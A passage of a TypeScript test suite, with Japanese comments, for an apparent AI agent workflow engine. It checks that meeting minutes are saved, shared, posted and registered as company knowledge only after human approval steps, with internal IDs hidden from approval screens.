  assert.equal(repo.knowledge.length, 1);
  const k = repo.knowledge[0]!;
  assert.equal(k.id, 'run-r1', '知識の ID は実行から決める');
  assert.equal(k.body, repo.artifacts[0]!.body, '成果物の本文をそのまま登録する');
  assert.match(k.title, /^営業定例の議事録（\d{4}-\d{2}-\d{2}）$/, '題名に日付を添える');
  assert.equal(k.kind, 'minutes');
  assert.equal(k.compartment, null);
  assert.equal(k.originRunId, 'r1');
  assert.equal(k.googleDerived, false, '貼り付けた記録は Google 由来ではない（ToDo・投稿は数えない）');
  const audit = repo.audits.find((a) => a.action === 'knowledge.register');
  assert.equal(audit?.actorId, 'u-member', '登録者は依頼した本人');
  assert.deepEqual(audit?.detail, { runId: 'r1', artifactId: repo.artifacts[0]!.id, googleDerived: false });
});

test('承認②の手前（承認①の直後）では、知識に登録しない', async () => {
  const extra = { tasks: [{ name: 'knowledge.register', args: { artifactId: 'x' } }] };
  // 1. AG-02 の定義のまま: 「起票」の段では知識の登録を使えない（段ごとのツール。第9.2.7節）
  const scoped = await runMinutes({ rejectShare: true, extra });
  const blocked = scoped.repo.steps.filter((x) => x.stepId === 'tasks')
    .flatMap((x) => ((x.output as { tools?: { name: string; error?: string }[] }).tools ?? []).filter((t) => t.name === 'knowledge.register'));
  assert.match(String(blocked[0]?.error), /この段（起票）では使えないツールです/);
  assert.equal(scoped.repo.knowledge.length, 0);
  // 2. 段ごとのツールが無くても、ツールそのものが「すべての承認のあと」でなければ登録しない（二重の守り）
  const unscoped = { ...AG02_MINUTES, steps: AG02_MINUTES.steps.map((st) => (st.type === 'agent' ? { ...st, tools: undefined } : st)) };
  const { repo } = await runMinutes({ rejectShare: true, extra, def: unscoped });
  const early = resultsOf(repo, 'tasks', 'knowledge.register');
  assert.equal(early[0]?.['registered'], false);
  assert.match(String(early[0]?.['reason']), /すべての承認/);
  assert.equal(repo.knowledge.length, 0, '承認②を却下したら知識に入らない');
});

test('承認のあとに作り直した成果物は、知識に登録しない', async () => {
  // 承認の直後の段は承認の前に組み立てられ、そこで作った下書きは承認の画面に出る（第9.3.3節）。
  // そこで、承認の直後の段の**さらに次**（組み立ての対象でない段）で別の議事録を作り、登録させようとする
  const SWAP_DEF: AgentDefinition = {
    schemaVersion: 1, id: 'swap-test', version: 1, name: 'テスト', category: 'test', description: 'テスト',
    locale: 'ja-JP', compartment: null, inputs: {},
    tools: ['document.create', 'knowledge.register', 'chat.post'],
    steps: [
      { id: 'draft', type: 'agent', instruction: '作る' },
      { id: 'gate', type: 'approval', approverRole: ['approver'], present: '議事録の内容' },
      { id: 'share', type: 'agent', instruction: '共有する' },
      { id: 'late', type: 'agent', instruction: '登録する' },
    ],
    constraints: [], limits: { maxSteps: 10, maxTokens: 10_000, timeoutSec: 60 },
  };
  const ctx = setup(SWAP_DEF, { name: 'noop', args: {} });
  ctx.repo.settings.automation.writeInternal = 'allow';
  const rounds: Record<string, number> = {};
  (ctx.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = {
    name: 'swap',
    async complete(req: LlmRequest) {
      const id = req.context?.stepId ?? '';
      const n = (rounds[id] = (rounds[id] ?? 0) + 1);
      const call = (c: unknown) => ({ text: '```tool\n' + JSON.stringify(c) + '\n```', tokensUsed: 1 });
      if (id === 'draft' && n === 1) return call({ name: 'document.create', args: { kind: 'minutes', title: '承認する議事録', body: '決定事項' } });
      if (id === 'share' && n === 1) return call({ name: 'chat.post', args: { space: 'general', text: '共有します' } });
      if (id === 'late' && n === 1) return call({ name: 'document.create', args: { kind: 'minutes', title: '差し替え', body: '承認していない内容' } });
      if (id === 'late' && n === 2) {
        const swapped = ctx.repo.artifacts.find((a) => a.title === '差し替え')!.id;
        return call({ name: 'knowledge.register', args: { artifactId: swapped } });
      }
      return { text: '終わりました。', tokensUsed: 1 };
    },
  };
  const r = await ctx.engine.advance(ctx.run);
  if (r.outcome !== 'awaiting_approval') assert.fail(r.outcome);
  await ctx.engine.decideApproval('t', r.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null);
  assert.equal((await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' })).outcome, 'completed');
  const res = resultsOf(ctx.repo, 'late', 'knowledge.register')[0];
  assert.equal(ctx.repo.knowledge.length, 0, '承認で見ていない成果物は登録しない');
  assert.match(String(res?.['reason']), /承認で確かめた成果物ではありません/);
});

test('承認の画面に、確認すること・判断するもの・承認すると行うことを出す（第9.3.3節）', async () => {
  const ctx = setup(AG02_MINUTES, { name: 'noop', args: {} });
  (ctx.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = minutesLlm(ctx.repo, {
    tasks: [{ name: 'tasks.create', args: { title: '資料を作る（担当: 山田）', due: '2026-09-29' } }],
  });
  const first = await ctx.engine.advance(ctx.run);
  if (first.outcome !== 'awaiting_approval') assert.fail(first.outcome);
  const a1 = ctx.repo.approvals.find((a) => a.id === first.approvalId)!;
  const lines = a1.present.split('\n');
  assert.equal(lines[0], '議事録の内容と、抽出した決定事項', '1 行目は定義の present（一覧・通知は 1 行目だけを出す）');
  assert.match(a1.present, /## 判断するもの[\s\S]*成果物「営業定例の議事録」[\s\S]*販促は A 案で進める/, '議事録の本文が出る');
  assert.match(a1.present, /## 承認すると[\s\S]*「起票」に進み/);
  assert.match(a1.present, /\*\*ToDo を登録します\*\*: A 案の準備（期限なし）/);
  assert.match(a1.present, /\*\*ToDo を登録します\*\*: 資料を作る（担当: 山田）（期限 2026年9月29日）/);
  assert.doesNotMatch(a1.present, /tasks\.create|\{"/, 'ツール名や JSON を出さない');
  assert.equal(ctx.repo.notifications.find((n) => n.kind === 'approval')?.body, '議事録の内容と、抽出した決定事項', '通知には中身を載せない');

  await ctx.engine.decideApproval('t', first.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null);
  const second = await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' });
  if (second.outcome !== 'awaiting_approval') assert.fail(second.outcome);
  const a2 = ctx.repo.approvals.find((a) => a.id === second.approvalId)!;
  assert.match(a2.present, /チャットのスペース「general」に投稿します\*\*:\n\s*> 議事録を共有します/, '投稿する本文そのものが出る');
  assert.match(a2.present, /社内の知識に登録します\*\*: 「営業定例の議事録」/, 'ID ではなく題名で出す');
  assert.doesNotMatch(a2.present, /成果物「営業定例の議事録」/, '前の承認で見せた成果物は繰り返さない');
  assert.match(a2.present, /### 起票（前の承認のあとに行ったこと）\n\n- \*\*ToDo を登録しました\*\*: A 案の準備/, '承認のあとに実行した段は、行ったことを出す');
  assert.doesNotMatch(a2.present, /### 起票\n/, '承認の前に書いた古い文は出さない');
});

test('承認の画面に出す推論の文から、内部の ID を取り除く。リンクは残す（2026-09-25 の表示の問題）', async () => {
  const text = [
    '作成された文書の成果物IDは以下の通りです。',
    '- `ce89528a-39bb-43ed-9016-5477965234ba`（営業定例の議事録）',
    '保存しました（ファイルID: `1fj5sWy8MjTdmlfBlz4F3ZFB50Wr7md_3Z7ReppMYPbY`）。',
    'リンク: https://docs.google.com/document/d/1fj5sWy8MjTdmlfBlz4F3ZFB50Wr7md_3Z7ReppMYPbY/edit',
    '実行 3c982953-a432-4011-bc8b-469c0f991e15 は終わりました。extraordinarily_long_identifier_name は語なので残す。',
  ].join('\n');
  assert.equal(hideInternalIds(text), [
    '- 営業定例の議事録',
    '保存しました。',
    'リンク: https://docs.google.com/document/d/1fj5sWy8MjTdmlfBlz4F3ZFB50Wr7md_3Z7ReppMYPbY/edit',
    '実行 は終わりました。extraordinarily_long_identifier_name は語なので残す。',
  ].join('\n'));
  // 画面の中の場所へのリンクの行き先の ID は残す（押して開けるように。第6.2.2.1節）。文の中の ID は消す
  assert.equal(hideInternalIds('[問い合わせを開く](/inquiries/ce89528a-39bb-43ed-9016-5477965234ba) ce89528a-39bb-43ed-9016-5477965234ba'),
    '[問い合わせを開く](/inquiries/ce89528a-39bb-43ed-9016-5477965234ba) ');

  // 推論が ID を書いても、承認の画面には出ない。推論への指示にも「ID を書かない」を入れる
  const ctx = setup(AG02_MINUTES, { name: 'noop', args: {} });
  const base = minutesLlm(ctx.repo);
  let system = '';
  (ctx.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = {
    name: 'id-writer',
    async complete(req: LlmRequest) {
      system = String(req.messages[0]?.content ?? '');
      if (req.context?.stepId === 'draft' && ctx.repo.artifacts.length > 0) {
        return { text: `作りました。成果物 ID: \`${ctx.repo.artifacts[0]!.id}\`\n<h3>要点</h3>`, tokensUsed: 1 };
      }
      return base.complete(req);
    },
  };
  const first = await ctx.engine.advance(ctx.run);
  if (first.outcome !== 'awaiting_approval') assert.fail(first.outcome);
  const present = ctx.repo.approvals.find((a) => a.id === first.approvalId)!.present;
  assert.ok(!present.includes(ctx.repo.artifacts[0]!.id), '成果物の ID を出さない');
  assert.match(present, /### 作成\n\n作りました。/);
  // 推論がタグで書いた見出しも、見出しとして出す。推論への指示にも「タグを使わない」を入れる（第6.2.2.1節）
  assert.match(present, /^#### 要点$/m);
  assert.match(system, /HTML のタグで書式を付けない/);
  assert.match(system, /利用者に見せる文には、成果物・ファイル・文書・実行などの ID を書かない/);
});

const REAL_MINUTES = `#### 議事録: M2Office 接続確認の打ち合わせ（テスト）

#### 会議情報
- 開催日: 2026年9月25日（金）
- 会議名: M2Office 接続確認の打ち合わせ（テスト）
- スペース: M2Office

#### 議事内容
- 三浦より、Google ドキュメントにも保存する機能の動作確認を行うことが述べられた。

#### 決定事項
- 確認終了後、結果を仕様書に記録する。
  - 期限: 2026-09-30
  - 担当: 三浦

#### 保留事項
- スプレッドシートの対応時期については、次回決定する。`;

test('段の文が成果物を繰り返すだけなら、承認の画面では省く（同じ議事録が 2 回並ばない。2026-09-25）', async () => {
  // 本物の推論が「取得」の段に書いた文（成果物と見出しの深さが違うだけ）
  const fetchText = `提供された入力に transcript が含まれているため、その内容を使用します。\n\n以下に議事録を作成いたします。\n\n---\n\n${REAL_MINUTES.replace(/^#### /gm, '### ')}\n\n---\n\n※タスクの起票は承認後に実施いたします。`;
  assert.equal(repeatsArtifact(fetchText, REAL_MINUTES), true);
  assert.equal(repeatsArtifact('記録は貼り付けられた文字起こしから取得しました（約 300 字）。', REAL_MINUTES), false, '短い報告は繰り返しではない');
  assert.equal(repeatsArtifact('決定事項\n確認終了後、結果を仕様書に記録する。', REAL_MINUTES), false, '一部を引いただけなら繰り返しではない');

  const ctx = setup(AG02_MINUTES, { name: 'noop', args: {} });
  const base = minutesLlm(ctx.repo);
  (ctx.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = {
    name: 'repeat',
    async complete(req: LlmRequest) {
      const id = String(req.context?.stepId ?? '');
      if (id === 'fetch') return { text: fetchText, tokensUsed: 1 };
      if (id === 'draft' && ctx.repo.artifacts.length === 0) {
        return { text: '```tool\n' + JSON.stringify({ name: 'document.create', args: { kind: 'minutes', title: '接続確認の議事録', body: REAL_MINUTES } }) + '\n```', tokensUsed: 1 };
      }
      if (id === 'draft') return { text: '作りました。', tokensUsed: 1 };
      return base.complete(req);
    },
  };
  const first = await ctx.engine.advance(ctx.run);
  if (first.outcome !== 'awaiting_approval') assert.fail(first.outcome);
  const present = ctx.repo.approvals.find((a) => a.id === first.approvalId)!.present;
  assert.match(present, /### 取得\n\n（下の成果物「接続確認の議事録」と同じ内容のため、省きました）/);
  assert.equal(present.split('スプレッドシートの対応時期については').length - 1, 1, '議事録の本文は成果物として 1 回だけ出る');
  assert.match(present, /### 作成\n\n作りました。/, '繰り返しでない段の文は出す');
});

test('承認の前に組み立てた操作を、承認のあとそのまま実行する。推論をやり直さない（ADR-0023）', async () => {
  const ctx = setup(AG02_MINUTES, { name: 'noop', args: {} });
  const base = minutesLlm(ctx.repo);
  const calls: string[] = [];
  (ctx.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = {
    name: 'count', async complete(req: LlmRequest) { calls.push(String(req.context?.stepId)); return base.complete(req); },
  };
  const admin = { id: 'u-admin', roles: ['admin', 'approver'] };
  const first = await ctx.engine.advance(ctx.run);
  if (first.outcome !== 'awaiting_approval') assert.fail(first.outcome);
  assert.ok(calls.includes('tasks'), '承認①の前に「起票」を組み立てる');
  assert.equal(ctx.connector.outbox.filter((o) => o.kind === 'chat').length, 0);
  assert.equal(ctx.repo.steps.find((s) => s.stepId === 'tasks')?.output && (ctx.repo.steps.find((s) => s.stepId === 'tasks')!.output as { planned?: boolean }).planned, true);
  const before = calls.length;
  await ctx.engine.decideApproval('t', first.approvalId, 'approved', admin, null);
  const second = await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' });
  if (second.outcome !== 'awaiting_approval') assert.fail(second.outcome);
  assert.equal(calls.slice(before).filter((x) => x === 'tasks').length, 0, '承認のあとに「起票」を推論し直さない');
  assert.ok(resultsOf(ctx.repo, 'tasks', 'tasks.create').every((r) => r['created'] === true), '組み立てた ToDo を実行した（記録の印は結果に置き換わる）');
  const made = (await ctx.connector.tasks.list({ tenantId: 't', userId: 'u-member' }, {})).filter((t) => t.title === 'A 案の準備');
  assert.equal(made.length, 1, '推論が同じ ToDo を 2 度出しても、1 度だけ作る');
  await ctx.engine.decideApproval('t', second.approvalId, 'approved', admin, null);
  const n = calls.length;
  assert.equal((await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' })).outcome, 'completed');
  assert.equal(calls.length, n, '承認②のあとも推論し直さない');
  const posted = ctx.connector.outbox.filter((o) => o.kind === 'chat');
  assert.deepEqual(posted.map((o) => (o.body as { text: string }).text), ['議事録を共有します'], '承認の画面に出した本文をそのまま投稿した');
  assert.equal(ctx.repo.knowledge.length, 1);
});

test('組み立てた操作は、保存でキーの並びが変わっても結果と突き合わせられる', async () => {
  // PostgreSQL の jsonb はキーを「短い順、同じ長さなら文字の順」に並べ直す。記憶上の保存では起きないため、同じ並べ方をまねる。
  // 引数は space, text の順で渡す。jsonb は text（4 文字）を先にするので、保存の前後で並びが変わる
  const ctx = setup(SHARE_DEF, { name: 'chat.post', args: { space: 'general', text: '共有' } });
  const jsonbOrder = (v: unknown): unknown => (Array.isArray(v) ? v.map(jsonbOrder)
    : v && typeof v === 'object' ? Object.fromEntries(Object.entries(v)
      .sort(([a], [b]) => a.length - b.length || (a < b ? -1 : a > b ? 1 : 0)).map(([k, x]) => [k, jsonbOrder(x)])) : v);
  const repo = ctx.repo as unknown as { appendRunStep: (t: string, st: RunStepLike) => Promise<void>; updateRunStep: (t: string, st: RunStepLike) => Promise<void> };
  type RunStepLike = { input: unknown; output: unknown };
  const append = repo.appendRunStep.bind(ctx.repo);
  const update = repo.updateRunStep.bind(ctx.repo);
  repo.appendRunStep = (t, st) => append(t, { ...st, input: jsonbOrder(st.input), output: jsonbOrder(st.output) });
  repo.updateRunStep = (t, st) => update(t, { ...st, input: jsonbOrder(st.input), output: jsonbOrder(st.output) });
  const r = await ctx.engine.advance(ctx.run);
  if (r.outcome !== 'awaiting_approval') assert.fail(r.outcome);
  await ctx.engine.decideApproval('t', r.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null);
  assert.equal((await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' })).outcome, 'completed');
  const tools = (ctx.repo.steps.find((st) => st.stepId === 'share')!.output as { tools: { pending?: string; result?: { posted?: boolean } }[] }).tools;
  assert.ok(tools.length > 0 && tools.every((t) => !t.pending && t.result?.posted === true), '印がすべて実行の結果に置き換わる');
  assert.equal(ctx.connector.outbox.filter((o) => o.kind === 'chat').length, 1, '投稿は 1 回');
});

/** 投稿先の確かめを差し替えて、共有の業務を承認の段まで進める（ADR-0024）。 */
async function shareUntilGate(space: string, findSpace: (input: string) => Promise<{ space: string; displayName: string | null } | { reason: string }>) {
  const ctx = setup(SHARE_DEF, { name: 'chat.post', args: { space, text: '議事録を共有します' } });
  ctx.connector.chat.findSpace = async (_p, input) => findSpace(input);
  const r = await ctx.engine.advance(ctx.run);
  if (r.outcome !== 'awaiting_approval') assert.fail(r.outcome);
  const present = ctx.repo.approvals.find((a) => a.id === r.approvalId)!.present;
  const approveAndFinish = async () => {
    await ctx.engine.decideApproval('t', r.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null);
    return (await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' })).outcome;
  };
  return { ctx, present, approveAndFinish };
}

test('承認の前に投稿先を探し、見つかったスペースへ承認のあとで投稿する（探し直さない。ADR-0024）', async () => {
  let lookups = 0;
  const { ctx, present, approveAndFinish } = await shareUntilGate('技術部', async (input) => {
    lookups += 1;
    return input === '技術部' ? { space: 'spaces/TECH', displayName: '技術部' } : { reason: '見つかりません' };
  });
  assert.match(present, /チャットのスペース「技術部」に投稿します\*\*:\n(?:- .*\n)*\s*> 議事録を共有します/, '確かめた名前で出す（届く先の説明の行を挟む。第16.7.12.1節）');
  assert.doesNotMatch(present, /spaces\/TECH/, '内部の ID は出さない');
  assert.doesNotMatch(present, /行えません/);
  assert.equal(ctx.connector.outbox.filter((o) => o.kind === 'chat').length, 0, '確かめるだけで投稿しない');
  const before = lookups;
  assert.equal(await approveAndFinish(), 'completed');
  const posted = ctx.connector.outbox.filter((o) => o.kind === 'chat').map((o) => (o.body as { space: string }).space);
  assert.deepEqual(posted, ['spaces/TECH'], '確かめたスペースの ID へ投稿した');
  assert.equal(lookups, before, '承認のあとに探し直さない');
  const tools = (ctx.repo.steps.find((st) => st.stepId === 'share')!.output as { tools: { pending?: string; result?: { posted?: boolean } }[] }).tools;
  assert.ok(tools.length > 0 && tools.every((t) => !t.pending && t.result?.posted === true), '引数を確かめた値に替えても、印は実行の結果に置き換わる');
});

test('投稿先が見つからなければ記録せず、承認の画面に「行えません」と理由を出す（ADR-0024）', async () => {
  const { ctx, present, approveAndFinish } = await shareUntilGate('技術部', async () => ({ reason: '「技術部」という名前のチャットのスペースが見つかりません' }));
  assert.match(present, /\*\*次のことは行えません（承認しても行いません）\*\*/);
  assert.match(present, /- \*\*チャットのスペース「技術部」に投稿します\*\*\n {2}- 理由: 「技術部」という名前のチャットのスペースが見つかりません/);
  assert.match(present, /却下して、依頼し直してください/);
  assert.doesNotMatch(present, /このとおりに行います/, '行えない投稿を「行うこと」に並べない');
  const share = ctx.repo.steps.find((st) => st.stepId === 'share')!.output as { tools: { error?: string }[] };
  assert.match(String(share.tools[0]?.error), /この操作は行えません/, '推論にも行えないと返す');
  assert.equal(await approveAndFinish(), 'completed', '承認すれば、行える分だけで進む');
  assert.equal(ctx.connector.outbox.filter((o) => o.kind === 'chat').length, 0, '投稿しない');
});

test('許可が足りないときは行えないと出し、Google に届かないときは記録して承認のあとで試す（ADR-0024）', async () => {
  const scope = await shareUntilGate('技術部', async () => {
    throw new ConnectorUnavailableError('insufficient-scope', 'この操作に要る Google の許可（Chat）がありません');
  });
  assert.match(scope.present, /行えません[\s\S]*理由: この操作に要る Google の許可（Chat）がありません/);

  const busy = await shareUntilGate('技術部', async () => {
    throw new ConnectorUnavailableError('unreachable', 'Chat（Google）が混み合っています');
  });
  assert.match(busy.present, /このとおりに行います[\s\S]*チャットのスペース「技術部」に投稿します/, '投稿は記録する');
  assert.match(busy.present, /承認の前に確かめられませんでした（Chat（Google）が混み合っています）。承認のあとで改めて試します/);
  assert.equal(await busy.approveAndFinish(), 'completed');
  assert.deepEqual(busy.ctx.connector.outbox.filter((o) => o.kind === 'chat').map((o) => (o.body as { space: string }).space), ['技術部'], '元の指定のまま投稿を試した');
});

/**
 * 議事録を Google ドキュメントにも保存する LLM（ADR-0025）。共有の段は、保存 → 結果の ID で社内に共有 → リンクを添えて投稿 → 知識に登録。
 *
 * @param connector 保存した文書の ID とリンクを引く（推論が結果を読んだものとして使う）
 */
function minutesDocsLlm(repo: MemoryRepo, connector: MockWorkspaceConnector): LlmProvider {
  const rounds: Record<string, number> = {};
  const base = minutesLlm(repo);
  return {
    name: 'minutes-docs',
    async complete(req: LlmRequest) {
      const id = String(req.context?.stepId ?? '');
      if (id !== 'share') return base.complete(req);
      const n = (rounds[id] = (rounds[id] ?? 0) + 1);
      const tool = (c: unknown[]) => ({ text: c.map((x) => '```tool\n' + JSON.stringify(x) + '\n```').join('\n'), tokensUsed: 1 });
      const artifactId = repo.artifacts[0]!.id;
      if (n === 1) return tool([{ name: 'docs.create', args: { artifactId, folderName: 'M2Office 議事録' } }]);
      if (n === 2) {
        const doc = (await connector.drive.search({ tenantId: 't', userId: 'u-member' }, { query: '営業定例の議事録' })).find((f) => f.kind === 'document');
        return tool([
          ...(doc ? [{ name: 'drive.share_company', args: { fileId: doc.id } }] : []),
          { name: 'chat.post', args: { space: 'general', text: `議事録を共有します${doc ? `\n議事録（Google ドキュメント）: ${doc.url ?? '（見本のためリンクなし）'}` : ''}` } },
          { name: 'knowledge.register', args: { artifactId } },
        ]);
      }
      return { text: '共有の準備ができました。', tokensUsed: 1 };
    },
  };
}

/** 議事録の作成を、Google ドキュメントに保存する形で承認②まで進める。 */
async function minutesWithDocs(user: { email?: string } = {}) {
  const ctx = setup(AG02_MINUTES, { name: 'noop', args: {} });
  if (user.email) ctx.repo.users = ctx.repo.users.map((u) => (u.id === 'u-member' ? { ...u, email: user.email! } : u));
  (ctx.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = minutesDocsLlm(ctx.repo, ctx.connector);
  const admin = { id: 'u-admin', roles: ['admin', 'approver'] };
  const first = await ctx.engine.advance(ctx.run);
  if (first.outcome !== 'awaiting_approval') assert.fail(first.outcome);
  const docsBeforeFirst = (await ctx.connector.drive.search({ tenantId: 't', userId: 'u-member' }, { query: '議事録' })).length;
  await ctx.engine.decideApproval('t', first.approvalId, 'approved', admin, null);
  const second = await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' });
  if (second.outcome !== 'awaiting_approval') assert.fail(second.outcome);
  const present = ctx.repo.approvals.find((a) => a.id === second.approvalId)!.present;
  const decide = async (d: 'approved' | 'rejected') => {
    await ctx.engine.decideApproval('t', second.approvalId, d, admin, null);
    if (d === 'approved') assert.equal((await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' })).outcome, 'completed');
  };
  return { ctx, present, decide, docsBeforeFirst };
}

test('AG-02 は承認①で確かめた議事録を Google ドキュメントに保存し、承認②のあとに社内に共有する（ADR-0025）', async () => {
  const { ctx, present, decide, docsBeforeFirst } = await minutesWithDocs();
  const P = { tenantId: 't', userId: 'u-member' };
  assert.equal(docsBeforeFirst, 0, '承認①の前には保存しない');
  const files = await ctx.connector.drive.search(P, { query: '' });
  const folder = files.find((f) => f.kind === 'folder' && f.name === 'M2Office 議事録');
  const doc = files.find((f) => f.kind === 'document' && /^営業定例の議事録（\d{4}-\d{2}-\d{2}）$/.test(f.name));
  assert.ok(folder, '「M2Office 議事録」フォルダを作る');
  assert.ok(doc, '題名は成果物の題名に日付を添える');
  assert.equal((await ctx.connector.drive.read(P, doc.id))!.text, ctx.repo.artifacts[0]!.body, '成果物の本文をそのまま保存する');

  assert.match(present, /## 承認の前に済ませたこと\n\n- \*\*Google ドキュメントに保存しました\*\*: 「営業定例の議事録（\d{4}-\d{2}-\d{2}）」（あなたのドライブ。まだ誰にも共有していません）/);
  assert.match(present, /\*\*会社の全員が閲覧できるようにします\*\*: 「営業定例の議事録（\d{4}-\d{2}-\d{2}）」（社外の人は見られません/, '共有するファイルの名前を出す');
  assert.match(present, /議事録（Google ドキュメント）:/, '投稿の本文にリンクの行が入る');
  assert.equal(ctx.connector.outbox.filter((o) => o.kind === 'drive.share_company').length, 0, '承認②の前には共有しない');

  await decide('approved');
  const shared = ctx.connector.outbox.filter((o) => o.kind === 'drive.share_company');
  assert.deepEqual(shared.map((o) => o.body), [{ fileId: doc.id, domain: 'x' }], '承認②のあとに、会社のドメインへ閲覧で共有する');
  assert.equal(ctx.connector.outbox.filter((o) => o.kind === 'chat').length, 1);
  assert.equal(ctx.repo.knowledge.length, 1);
});

test('承認の前の組み立てでは、記録された操作のあとも、段の残りの操作をすべて出させる（2026-09-25 の不具合）', async () => {
  // 本物の推論は、社内への共有が「記録された」と見ると、承認待ちとして投稿と登録を出さずに終えた。
  // それをまねる推論: 段の指示に組み立ての説明が無ければ、記録を見た時点で止まる
  const ctx = setup(AG02_MINUTES, { name: 'noop', args: {} });
  const base = minutesLlm(ctx.repo);
  const rounds: Record<string, number> = {};
  const P = { tenantId: 't', userId: 'u-member' };
  (ctx.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = {
    name: 'cautious',
    async complete(req: LlmRequest) {
      const id = String(req.context?.stepId ?? '');
      if (id !== 'share') return base.complete(req);
      const n = (rounds[id] = (rounds[id] ?? 0) + 1);
      const tool = (c: unknown[]) => ({ text: c.map((x) => '```tool\n' + JSON.stringify(x) + '\n```').join('\n'), tokensUsed: 1 });
      const artifactId = ctx.repo.artifacts[0]!.id;
      if (n === 1) return tool([{ name: 'docs.create', args: { artifactId, folderName: 'M2Office 議事録' } }]);
      const doc = (await ctx.connector.drive.search(P, { query: '営業定例の議事録' })).find((f) => f.kind === 'document')!;
      if (n === 2) return tool([{ name: 'drive.share_company', args: { fileId: doc.id } }]);
      const told = String(req.messages[1]?.content ?? '').includes('最後まですべて呼ぶこと');
      if (n === 3 && told) {
        return tool([{ name: 'chat.post', args: { space: 'general', text: '議事録を共有します' } }, { name: 'knowledge.register', args: { artifactId } }]);
      }
      return { text: '社内共有は承認待ちのため、投稿と登録はまだ行いません。', tokensUsed: 1 };
    },
  };
  const admin = { id: 'u-admin', roles: ['admin', 'approver'] };
  const first = await ctx.engine.advance(ctx.run);
  if (first.outcome !== 'awaiting_approval') assert.fail(first.outcome);
  await ctx.engine.decideApproval('t', first.approvalId, 'approved', admin, null);
  const second = await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' });
  if (second.outcome !== 'awaiting_approval') assert.fail(second.outcome);
  const present = ctx.repo.approvals.find((a) => a.id === second.approvalId)!.present;
  assert.match(present, /会社の全員が閲覧できるようにします/);
  assert.match(present, /チャットのスペース「general」に投稿します/, '記録のあとも、投稿を出させる');
  assert.match(present, /社内の知識に登録します/, '記録のあとも、知識への登録を出させる');
});

test('承認②を却下したら、保存した文書は本人のドライブに残り、共有も投稿もしない', async () => {
  const { ctx, decide } = await minutesWithDocs();
  await decide('rejected');
  assert.equal((await ctx.connector.drive.search({ tenantId: 't', userId: 'u-member' }, { query: '営業定例の議事録' })).length, 1, '文書は残る');
  assert.equal(ctx.connector.outbox.filter((o) => o.kind === 'drive.share_company' || o.kind === 'chat').length, 0);
});

test('個人向けの Google アカウントでは、会社の全員への共有を行えないと出す', async () => {
  const { ctx, present, decide } = await minutesWithDocs({ email: 'someone@gmail.com' });
  assert.match(present, /次のことは行えません[\s\S]*会社の全員が閲覧できるようにします[\s\S]*理由: 個人向けの Google アカウントでは、会社の全員への共有はできません/);
  await decide('approved');
  assert.equal(ctx.connector.outbox.filter((o) => o.kind === 'drive.share_company').length, 0);
  assert.equal(ctx.connector.outbox.filter((o) => o.kind === 'chat').length, 1, '行える分（投稿）は進める');
});

test('Google ドキュメントに保存できなくても業務は止めず、承認の画面に理由を出す', async () => {
  const ctx = setup(AG02_MINUTES, { name: 'noop', args: {} });
  ctx.connector.docs.create = async () => { throw new ConnectorUnavailableError('insufficient-scope', 'この操作に要る Google の許可（ドキュメント）がありません'); };
  (ctx.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = minutesDocsLlm(ctx.repo, ctx.connector);
  const admin = { id: 'u-admin', roles: ['admin', 'approver'] };
  const first = await ctx.engine.advance(ctx.run);
  if (first.outcome !== 'awaiting_approval') assert.fail(first.outcome);
  await ctx.engine.decideApproval('t', first.approvalId, 'approved', admin, null);
  const second = await ctx.engine.advance({ ...(await ctx.repo.getRun('t', 'r1'))!, status: 'running' });
  if (second.outcome !== 'awaiting_approval') assert.fail(`保存に失敗しても承認②で止まる: ${second.outcome}`);
  const present = ctx.repo.approvals.find((a) => a.id === second.approvalId)!.present;
  assert.match(present, /\*\*Google ドキュメントに保存できませんでした\*\*: この操作に要る Google の許可（ドキュメント）がありません/);
  assert.doesNotMatch(present, /議事録（Google ドキュメント）:/, 'リンクを添えない');
});

test('docs.create の artifactId は、承認で確かめた成果物だけを保存する', async () => {
  const ctx = setup(AG02_MINUTES, { name: 'noop', args: {} });
  const res = await docsCreateTool().invoke({ artifactId: 'none' }, {
    tenantId: 't', userId: 'u-member', runId: 'r1', compartment: null,
    repo: ctx.repo as unknown as Repository, connector: ctx.connector, files: new MemoryFileStore(),
  }) as { created: boolean; reason: string };
  assert.equal(res.created, false);
  assert.match(res.reason, /この実行で作った成果物が見つかりません。Google ドキュメントに保存しませんでした/);
});

test('道具の足りなさは、名前の形のものだけを数える（第54.4.8節）', () => {
  assert.equal(toolGapName('gmail.send'), 'gmail.send');
  assert.equal(toolGapName(' acct.list_invoices '), 'acct.list_invoices');
  assert.equal(toolGapName('請求書を送る'), null, '推論が書いた文は残さない');
  assert.equal(toolGapName('send'), null);
  assert.equal(toolGapName('x.skill.a.loans.add'), null, '表の道具は数えない');
  assert.equal(toolGapName(`a.${'b'.repeat(70)}`), null);
  assert.deepEqual(toolGaps('refused', ['gmail.send', 'gmail.send', 42, 'メールを送って']), [{ kind: 'refused', tool: 'gmail.send' }]);
});

test('拡張機能の業務が断られた道具と、約束と違う形で返した道具を数える。内蔵の業務の断りは数えない（第54.4.8節）', async () => {
  const DEF: AgentDefinition = {
    schemaVersion: 1, id: 'gap-test', version: 1, name: 'テスト', category: 'skill', description: 'テスト',
